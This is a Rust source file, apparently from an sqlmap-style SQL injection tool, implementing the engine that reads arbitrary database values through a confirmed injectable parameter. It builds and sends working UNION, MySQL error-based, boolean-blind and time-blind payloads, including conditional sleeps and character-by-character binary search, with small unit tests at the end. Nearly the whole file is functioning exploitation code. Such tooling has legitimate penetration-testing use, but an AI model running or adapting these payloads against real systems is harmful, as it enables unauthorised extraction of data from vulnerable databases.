//! Data-retrieval engine.
//!
//! Detection (v0.1) proves a parameter is injectable. Extraction (v0.2) turns a
//! confirmed injection point into a primitive that can read the value of an
//! arbitrary SQL *scalar* expression from the back-end, using whichever
//! technique is available — in preference order:
//!
//! 1. **UNION** — reflect the expression into the visible column; one request.
//! 2. **Error-based** — surface the expression inside a DBMS error; one request
//!    (but truncates at ~32 chars on MySQL, so it is only used for short values
//!    unless nothing better is available).
//! 3. **Boolean-blind** — binary-search every character via true/false pages.
//! 4. **Time-blind** — binary-search every character via conditional delays.
//!
//! [`establish`] confirms which strategy works against the target and returns a
//! [`Retriever`]; the enumeration layer then issues high-level reads against it.

use crate::detect::{place_in_scope, Baseline, DetectCtx};
use crate::model::{InjectionPoint, Parameter};
use anyhow::{anyhow, Result};
use rsmap_http::{PageSignature, Response};
use rsmap_payloads::{
    default_boundaries, dialect::Dialect, generic::union_exprs, mysql, Boundary, Dbms, Technique,
};

/// Markers framing a UNION/error-surfaced value so it can be sliced out of the
/// page. Hex forms are injected (quote-free); ASCII forms are searched for.
const MARK_PRE: &str = "qQrSmp";
const MARK_POST: &str = "pMsRqQ";
const MARK_PRE_HEX: &str = "0x715172536d70";

/// Largest string length the blind engine will read (bounds request count).
const MAX_BLIND_LEN: usize = 4096;
/// Upper bound of the character-code search (covers ASCII + Latin-1).
/// shortcut: Latin-1 only; multibyte/UTF-8 values read wrong. Upgrade when
/// extracting non-Latin-1 data (widen the search and decode per-codepoint).
const MAX_CHAR_CODE: u32 = 255;

/// How a confirmed point yields data.
#[derive(Debug, Clone)]
pub enum Strategy {
    /// A `UNION ALL SELECT` with `cols` columns, value placed at `pos`.
    Union { cols: usize, pos: usize },
    /// MySQL error-based (extractvalue/updatexml); may truncate long values.
    ErrorBased,
    /// Boolean-blind, with page signatures of a known-true and known-false
    /// probe captured at establish time to classify later probes.
    Boolean {
        true_sig: PageSignature,
        false_sig: PageSignature,
    },
    /// Time-blind: a probe counts as "true" when it delays past `threshold_ms`.
    Time { threshold_ms: u128 },
}

impl Strategy {
    pub fn label(&self) -> &'static str {
        match self {
            Strategy::Union { .. } => "UNION query",
            Strategy::ErrorBased => "error-based",
            Strategy::Boolean { .. } => "boolean-based blind",
            Strategy::Time { .. } => "time-based blind",
        }
    }
}

/// A reusable reader bound to one injection point and strategy.
pub struct Retriever<'a> {
    ctx: &'a DetectCtx,
    param: Parameter,
    boundary: &'static Boundary,
    strategy: Strategy,
    dialect: Dialect,
    pub dbms: Dbms,
}

impl<'a> Retriever<'a> {
    pub fn dialect(&self) -> &Dialect {
        &self.dialect
    }

    pub fn strategy(&self) -> &Strategy {
        &self.strategy
    }

    /// Read the value of a SQL scalar expression, or `None` if it is NULL/empty
    /// or could not be surfaced.
    pub async fn retrieve_string(&self, expr: &str) -> Result<Option<String>> {
        match &self.strategy {
            Strategy::Union { cols, pos } => self.retrieve_union(expr, *cols, *pos).await,
            Strategy::ErrorBased => self.retrieve_error(expr).await,
            Strategy::Boolean { .. } | Strategy::Time { .. } => self.retrieve_blind(expr).await,
        }
    }

    /// Read a value expected to be a non-negative integer (row counts). A NULL
    /// or empty read is a genuine zero; a non-empty value that is not a number
    /// means the channel returned garbage, which is surfaced as an error rather
    /// than masked as "0 rows".
    pub async fn retrieve_count(&self, expr: &str) -> Result<usize> {
        match self.retrieve_string(expr).await? {
            Some(s) => {
                let t = s.trim();
                if t.is_empty() {
                    Ok(0)
                } else {
                    t.parse::<usize>()
                        .map_err(|_| anyhow!("expected a numeric count but read {t:?}"))
                }
            }
            None => Ok(0),
        }
    }

    // ---- UNION -----------------------------------------------------------

    async fn retrieve_union(&self, expr: &str, cols: usize, pos: usize) -> Result<Option<String>> {
        // CONCAT(pre, value, post) so the slice is unambiguous even when the
        // value is empty or embedded in surrounding markup.
        let wrapped = format!("CONCAT({MARK_PRE_HEX},({expr}),{})", post_hex());
        let payload = union_exprs(cols, pos, &wrapped);
        let value = self.ctx.inject(&self.param, self.boundary, &payload);
        let resp = self.ctx.request(&self.param, &value).await?;
        Ok(slice_between(&resp.body, MARK_PRE, MARK_POST))
    }

    // ---- error-based -----------------------------------------------------

    async fn retrieve_error(&self, expr: &str) -> Result<Option<String>> {
        // sqlmap-style payloads already wrap the expression with 0x7e ('~').
        for payload in mysql::error_payloads(expr) {
            let value = self.ctx.inject(&self.param, self.boundary, &payload);
            let resp = self.ctx.request(&self.param, &value).await?;
            if let Some(v) = slice_error_value(&resp.body) {
                return Ok(Some(v));
            }
        }
        Ok(None)
    }

    // ---- blind (boolean / time) -----------------------------------------

    async fn retrieve_blind(&self, expr: &str) -> Result<Option<String>> {
        let len = self.blind_length(expr).await?;
        if len == 0 {
            return Ok(Some(String::new()));
        }
        let mut out = String::with_capacity(len);
        for pos in 1..=len {
            let code = self.blind_char_code(expr, pos).await?;
            if code == 0 {
                break; // treat a 0 byte as end-of-string
            }
            out.push(char::from_u32(code).unwrap_or('?'));
        }
        Ok(Some(out))
    }

    /// Binary-search `LENGTH(expr)`.
    async fn blind_length(&self, expr: &str) -> Result<usize> {
        let len_expr = self.dialect.length(expr);
        // Exponentially find an upper bound where `len > hi` is false.
        let mut hi = 1usize;
        while self.eval_cond(&format!("{len_expr}>{hi}")).await? {
            hi = hi.saturating_mul(2);
            if hi >= MAX_BLIND_LEN {
                hi = MAX_BLIND_LEN;
                break;
            }
        }
        // Smallest n with `len > n` false equals the length.
        let (mut lo, mut hi) = (0usize, hi);
        while lo < hi {
            let mid = (lo + hi) / 2;
            if self.eval_cond(&format!("{len_expr}>{mid}")).await? {
                lo = mid + 1;
            } else {
                hi = mid;
            }
        }
        Ok(lo)
    }

    /// Binary-search the character code at 1-based `pos`.
    async fn blind_char_code(&self, expr: &str, pos: usize) -> Result<u32> {
        let ch_expr = self.dialect.char_code_at(expr, pos);
        let (mut lo, mut hi) = (0u32, MAX_CHAR_CODE);
        while lo < hi {
            let mid = (lo + hi) / 2;
            if self.eval_cond(&format!("{ch_expr}>{mid}")).await? {
                lo = mid + 1;
            } else {
                hi = mid;
            }
        }
        Ok(lo)
    }

    /// Evaluate a boolean SQL condition through the live point.
    async fn eval_cond(&self, cond: &str) -> Result<bool> {
        match &self.strategy {
            Strategy::Boolean {
                true_sig,
                false_sig,
            } => {
                let payload = format!(" AND ({cond})");
                let value = self.ctx.inject(&self.param, self.boundary, &payload);
                let resp = self.ctx.request(&self.param, &value).await?;
                Ok(self.classify_true(&resp, true_sig, false_sig))
            }
            Strategy::Time { threshold_ms } => {
                let sleeper = self.dialect.cond_sleep(cond, self.ctx.time_sec.max(1));
                let payload = format!(" AND {sleeper}");
                let value = self.ctx.inject(&self.param, self.boundary, &payload);
                let resp = self.ctx.request(&self.param, &value).await?;
                Ok(resp.elapsed.as_millis() >= *threshold_ms)
            }
            _ => Err(anyhow!("eval_cond is only valid for blind strategies")),
        }
    }

    /// Classify a boolean-blind response as true or false.
    fn classify_true(
        &self,
        resp: &Response,
        true_sig: &PageSignature,
        false_sig: &PageSignature,
    ) -> bool {
        if self.ctx.match_opts.is_active() {
            return self.ctx.match_opts.page_is_true(resp);
        }
        let sig = PageSignature::from_response(resp);
        sig.ratio(true_sig) >= sig.ratio(false_sig)
    }
}

/// POST marker hex, kept as a function to document its byte value (`pMsRqQ`).
fn post_hex() -> String {
    let hex: String = MARK_POST.bytes().map(|b| format!("{b:02x}")).collect();
    format!("0x{hex}")
}

/// Extract text strictly between the first `pre` and the following `post`.
fn slice_between(body: &str, pre: &str, post: &str) -> Option<String> {
    let start = body.find(pre)? + pre.len();
    let rest = &body[start..];
    let end = rest.find(post)?;
    Some(rest[..end].to_string())
}

/// Pull a value out of a MySQL error message that wrapped it with `~` (0x7e),
/// e.g. `XPATH syntax error: '~shop'`.
fn slice_error_value(body: &str) -> Option<String> {
    let idx = body.find('~')?;
    let rest = &body[idx + 1..];
    // Stop at the first terminator the error adds after the value.
    let end = rest.find(['\'', '~', '"', '\n']).unwrap_or(rest.len());
    let v = rest[..end].trim();
    if v.is_empty() {
        None
    } else {
        Some(v.to_string())
    }
}

/// Confirm a working extraction strategy against the target and build a
/// [`Retriever`]. When `hint` names a point detection already confirmed, that
/// point is re-confirmed first, skipping the full parameter/boundary scan;
/// otherwise every in-scope parameter and boundary is tried. Returns `None` if
/// none can be established.
pub async fn establish<'a>(
    ctx: &'a DetectCtx,
    hint: Option<&InjectionPoint>,
) -> Result<Option<Retriever<'a>>> {
    let baseline = Baseline::capture(ctx).await?;

    // Fast path: re-confirm the point detection already found.
    if let Some(ip) = hint {
        if let (Some(param), Some(boundary)) = (
            ctx.target
                .params
                .iter()
                .find(|p| p.place == ip.place && p.name == ip.parameter),
            default_boundaries().iter().find(|b| b.label == ip.boundary),
        ) {
            if let Some(r) = try_point(ctx, param, boundary, &baseline).await? {
                return Ok(Some(r));
            }
        }
    }

    // Full scan, restricted to parameters in scope for the configured level
    // (matching detection, so enumeration never probes a place detection skips).
    for param in ctx
        .target
        .params
        .iter()
        .filter(|p| place_in_scope(p.place, ctx.level))
    {
        for boundary in default_boundaries() {
            if let Some(r) = try_point(ctx, param, boundary, &baseline).await? {
                return Ok(Some(r));
            }
        }
    }
    Ok(None)
}

/// Try to establish a retriever at one (param, boundary), in read-speed order
/// (UNION, boolean, error, time), limited to the techniques the context enables.
async fn try_point<'a>(
    ctx: &'a DetectCtx,
    param: &Parameter,
    boundary: &'static Boundary,
    baseline: &Baseline,
) -> Result<Option<Retriever<'a>>> {
    let wants = |t: Technique| ctx.techniques.contains(&t);

    // DBMS for this point (forced, passive, or active MySQL probe);
    // default to MySQL for the blind dialect when unknown.
    let dbms = crate::fingerprint::detect_dbms(ctx, param, boundary, baseline)
        .await?
        .or(ctx.forced_dbms)
        .unwrap_or(Dbms::MySql);
    let dialect = Dialect::for_dbms(dbms);

    if wants(Technique::Union) {
        if let Some((cols, pos)) = find_union(ctx, param, boundary).await? {
            return Ok(Some(Retriever {
                ctx,
                param: param.clone(),
                boundary,
                strategy: Strategy::Union { cols, pos },
                dialect,
                dbms,
            }));
        }
    }

    if wants(Technique::BooleanBlind) {
        if let Some((true_sig, false_sig)) = confirm_boolean(ctx, param, boundary, baseline).await?
        {
            return Ok(Some(Retriever {
                ctx,
                param: param.clone(),
                boundary,
                strategy: Strategy::Boolean {
                    true_sig,
                    false_sig,
                },
                dialect,
                dbms,
            }));
        }
    }

    if wants(Technique::Error)
        && dbms == Dbms::MySql
        && confirm_error(ctx, param, boundary, baseline).await?
    {
        return Ok(Some(Retriever {
            ctx,
            param: param.clone(),
            boundary,
            strategy: Strategy::ErrorBased,
            dialect,
            dbms,
        }));
    }

    if wants(Technique::TimeBlind) {
        if let Some(threshold_ms) = confirm_time(ctx, param, boundary, baseline).await? {
            return Ok(Some(Retriever {
                ctx,
                param: param.clone(),
                boundary,
                strategy: Strategy::Time { threshold_ms },
                dialect,
                dbms,
            }));
        }
    }

    Ok(None)
}

/// Find a UNION column count and reflecting position for this point.
async fn find_union(
    ctx: &DetectCtx,
    param: &Parameter,
    boundary: &Boundary,
) -> Result<Option<(usize, usize)>> {
    use rand::Rng;
    for cols in 1..=ctx.union_cols_max {
        for pos in 0..cols {
            let mk = format!("rSmAp{:08x}", rand::thread_rng().gen::<u32>());
            // Reuse the literal-marker UNION probe from detection.
            let payload = rsmap_payloads::generic::union_nulls(cols, Some(pos), &mk);
            let value = ctx.inject(param, boundary, &payload);
            let resp = ctx.request(param, &value).await?;
            if resp.body.contains(&mk) {
                return Ok(Some((cols, pos)));
            }
        }
    }
    Ok(None)
}

/// Confirm boolean-blind at this point; return the true/false reference sigs.
async fn confirm_boolean(
    ctx: &DetectCtx,
    param: &Parameter,
    boundary: &Boundary,
    baseline: &Baseline,
) -> Result<Option<(PageSignature, PageSignature)>> {
    let tv = ctx.inject(param, boundary, " AND 1=1");
    let fv = ctx.inject(param, boundary, " AND 1=2");
    let tr = ctx.request(param, &tv).await?;
    let fr = ctx.request(param, &fv).await?;
    if crate::techniques::evaluate_pair(ctx, baseline, &tr, &fr).is_some() {
        Ok(Some((
            PageSignature::from_response(&tr),
            PageSignature::from_response(&fr),
        )))
    } else {
        Ok(None)
    }
}

/// Confirm MySQL error-based retrieval is possible at this point.
async fn confirm_error(
    ctx: &DetectCtx,
    param: &Parameter,
    boundary: &Boundary,
    baseline: &Baseline,
) -> Result<bool> {
    let baseline_err = rsmap_payloads::errors::match_error(&baseline.response.body);
    for payload in mysql::error_payloads(mysql::version_expr()) {
        let value = ctx.inject(param, boundary, &payload);
        let resp = ctx.request(param, &value).await?;
        if let Some(found) = rsmap_payloads::errors::match_error(&resp.body) {
            if baseline_err != Some(found) {
                return Ok(true);
            }
        }
    }
    Ok(false)
}

/// Confirm time-blind at this point; return the delay threshold in ms.
async fn confirm_time(
    ctx: &DetectCtx,
    param: &Parameter,
    boundary: &Boundary,
    baseline: &Baseline,
) -> Result<Option<u128>> {
    let secs = ctx.time_sec.max(1);
    let threshold_ms = (secs as u128) * 1000 * 9 / 10; // 0.9 * delay
    if baseline.response.elapsed.as_millis() >= threshold_ms {
        return Ok(None);
    }
    // A conditional sleep that is always true.
    let sleeper = Dialect::for_dbms(Dbms::MySql).cond_sleep("1=1", secs);
    let payload = format!(" AND {sleeper}");
    let value = ctx.inject(param, boundary, &payload);
    let r1 = ctx.request(param, &value).await?;
    if r1.elapsed.as_millis() < threshold_ms {
        return Ok(None);
    }
    let r2 = ctx.request(param, &value).await?;
    if r2.elapsed.as_millis() < threshold_ms {
        return Ok(None);
    }
    Ok(Some(threshold_ms))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn slice_between_extracts_value() {
        let body = format!("<p>noise {MARK_PRE}shop{MARK_POST} more</p>");
        assert_eq!(
            slice_between(&body, MARK_PRE, MARK_POST),
            Some("shop".into())
        );
        assert_eq!(slice_between("no markers", MARK_PRE, MARK_POST), None);
    }

    #[test]
    fn slice_error_value_reads_after_tilde() {
        let body = "XPATH syntax error: '~8.0.35'";
        assert_eq!(slice_error_value(body), Some("8.0.35".into()));
    }

    #[test]
    fn post_hex_is_marker_bytes() {
        // 'pMsRqQ' => 70 4d 73 52 71 51
        assert_eq!(post_hex(), "0x704d73527151");
    }

    #[test]
    fn pre_hex_matches_marker() {
        let hex: String = MARK_PRE.bytes().map(|b| format!("{b:02x}")).collect();
        assert_eq!(format!("0x{hex}"), MARK_PRE_HEX);
    }
}
